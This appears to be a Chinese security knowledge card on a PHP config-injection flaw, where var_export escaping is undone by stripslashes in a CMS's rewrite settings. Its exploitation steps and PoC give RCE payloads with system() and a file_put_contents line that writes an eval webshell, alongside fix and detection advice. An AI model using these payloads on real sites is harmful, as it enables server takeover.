---
id: web-php-rce-var-export-stripslashes-config-injection
title: PHP 配置写入双重转义：var_export 生成 \' 后 stripslashes 还原单引号，伪静态配置被注入代码
type: scenario
domain: web
path: web/php/rce
technique: php-var-export-stripslashes-config-code-injection
aliases:
- var_export stripslashes 代码注入
- 伪静态设置 getshell
- update_config 代码注入
- URL 后缀插马
- 配置写入双重转义
tags:
- php
- rce
- config-injection
- var-export
- stripslashes
- double-escaping
- cms
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V838
  verified_at: '2026-11-16T01:47:20+08:00'
  notes: 已对照原文（xz.aliyun.com/news/10436）与18张图逐张核对：图08 后台伪静态设置（URL 后缀 test、参数分割符 /）；图09/10 注入后再次打开伪静态设置页渲染 phpinfo（PHP 5.5.9 / Windows NT 6.2），配置文件为 'URL_HTML_SUFFIX' => 'test',phpinfo(),//'；图11 url() 取 url_suffix 组  并 update_config；图12 update_config 使用 file_put_contents(... stripslashes(var_export(, true)) ...)，与卡片所述『先 var_export 转义再去 stripslashes』双重转义缺陷完全一致；原文明确说明 \' 被 stripslashes 删成 ' 从而注入。卡片 PoC/RCE 变体/边界均符合原文，注明原文仅以 phpinfo 验证（无 system 执行截图）属实。注：文中上传 getshell 点（图01-07，附件设置追加 php、上传 .php 成功并访问 phpinfo）与现有卡 web-generic-file-upload-admin-upload-type-setting-append-php 同场景，作者跳过正确。dedup 仅自匹配，候选（empirebak 配置注入、install 未转义 dbname、stripslashes 绕过等）均 related/new；dup-scan 无涉及 pair。原文未给 CMS 版本，未设 affected_versions。未验证点：未复现。卡片未修改。
---

## 一句话结论

当后台「伪静态设置」把用户提交的 URL 后缀等参数交给 `update_config()` 写入 PHP 配置文件时，代码先用 `var_export($config, true)` 生成 PHP 数组字面量、再套 `stripslashes()`：`var_export` 会把字符串里的单引号转义成 `\'`，`stripslashes` 又把反斜杠删掉、还原成裸单引号，于是攻击者提交 `test',phpinfo(),//` 即可闭合配置数组中的字符串并注入任意 PHP 代码，访问（`require`）该配置文件时执行。

## 原理

- **配置写入流程**：伪静态设置页 `url()` 接收 `url_suffix` 等参数组成 `$new_config`，调用 `update_config($new_config, CONF_PATH.'url.php')`；后者 `require` 旧配置、`array_merge` 后用 `file_put_contents` 重写：
  `"<?php \nreturn " . stripslashes(var_export($config, true)) . ";\n"`。
- **var_export 的转义**：`var_export` 输出 PHP 代码形式的数组，字符串值用单引号包裹，值中的 `'` 被转义为 `\'`。因此正常值 `test` 生成 `'URL_HTML_SUFFIX' => 'test'`。
- **stripslashes 的破坏**：`stripslashes()` 会删除反斜杠，把 `var_export` 生成的 `\'` 还原成 `'`。原本用于“去掉多余转义”的调用发生在代码生成之后，等于把安全转义撤销了；生成的文件里字符串引号不再配对。
- **注入如何成立**：提交 URL 后缀 `test',phpinfo(),//`，经上述两步生成：
  ```php
  'URL_HTML_SUFFIX' => 'test',phpinfo(),//',
  ```
  第一个 `'` 闭合原字符串，`phpinfo()` 成为数组元素表达式，`//` 注释掉行尾残留，文件仍是合法 PHP。下次加载该配置（访问伪静态设置页等会 `require url.php`）即执行 `phpinfo()`；换成 `system($_GET[1])` 或写文件代码即可 RCE。
- **为什么难被普通过滤发现**：攻击者提交的只是普通字符串，过滤若只检查输入中的引号/危险函数，可能放过；真正的缺陷在“先转义后去转义”的处理顺序，输入侧过滤不是根因。
- **成立条件**：后台配置入口可写 PHP 配置文件；配置目录可写；配置文件会被 Web 进程 `require`（或被 Web 直接访问）；写入内容未再做语法校验。

## 触发条件

- 已获得后台管理员会话（或其他可调用伪静态/配置保存接口的权限）。
- 配置保存功能把可控参数写入 `.php` 配置文件，且使用 `var_export` + `stripslashes`（或等价的先转义后去转义）组合。
- 配置文件可被 PHP `require` 或 HTTP 访问，配置文件目录对 Web 进程可写。
- 输入参数未做严格的 PHP 字面量校验。

## 利用步骤

1. 登录后台，进入「伪静态设置」等会写 `url.php`/config 的功能，确认参数（URL 后缀、参数分隔符等）保存后写入 PHP 数组配置。
2. 在 URL 后缀等字段提交 `test',phpinfo(),//`，保存。
3. 访问任意会 `require` 该配置的页面（如再次打开伪静态设置页），若出现 `phpinfo()` 页面即注入成功。
4. 换成 RCE 载荷（如 `test',system($_GET[1]),//` 或 `test',eval($_POST[1]),//`），访问配置页并带参数执行命令。
5. 或写入一句话到 Web 目录：`test',file_put_contents('shell.php','<?php eval($_POST[1]);?>'),//`。
6. 清理：恢复原配置值，删除写入的文件。

## PoC

```text
# 后台伪静态设置，URL 后缀字段提交
test',phpinfo(),//

# 生成的 url.php 片段
'URL_HTML_SUFFIX' => 'test',phpinfo(),//',
```

```text
# RCE 变体
test',system($_GET[1]),//
访问 /index.php?g=admin&m=...&1=whoami（任意 require url.php 的入口）

test',file_put_contents('shell.php','<?php eval($_POST[1]);?>'),//
```

说明：原文在 Windows + PHP 5.5 环境以 `phpinfo()` 验证；未给出 `system` 执行截图。

## 变体与关联

- [[web-php-rce-empirebak-backup-tablename-config-injection]]：同属“用户输入拼进 PHP 配置文件”导致代码执行，但该卡是备份参数直接拼接，本卡是 `var_export`/`stripslashes` 双重转义缺陷。
- [[web-php-discuz-utility-convert-saveconfig-key-injection-webshell]]：同属配置写入代码注入，注入点是数组键名的注释行；本卡是字符串值闭合。
- 变体：使用 `json_encode`/`serialize` 后再 `stripslashes`、`addslashes` 后再 `str_replace` 等“转义与去转义顺序错误”的写法都可能产生同类注入。
- 变体（落点）：配置写 PHP 文件、模板缓存、日志、语言包等可被 `require`/`include` 的文件。
- 边界：配置目录不可写、配置文件不被 PHP 解析、写入前做严格白名单/正则校验、使用 `var_export` 后不再去转义时失效。

## 检测与防御

- **修复**：不要对 `var_export` 的结果调用 `stripslashes`；配置写入使用安全的序列化（JSON + 常量解析）或对值做严格白名单；禁止后台直接编辑会生成 PHP 代码的配置。
- **检测**：配置文件中出现 `phpinfo()`、`system(`、`eval(`、`file_put_contents` 等函数调用；后台配置保存后紧跟 `require` 配置的请求与命令执行；`.php` 配置文件内容异常变化。
- **加固**：配置文件移出 Web 根、目录不可写；后台配置变更审计与二次确认；禁用危险函数或限制 PHP 配置文件的写入权限。
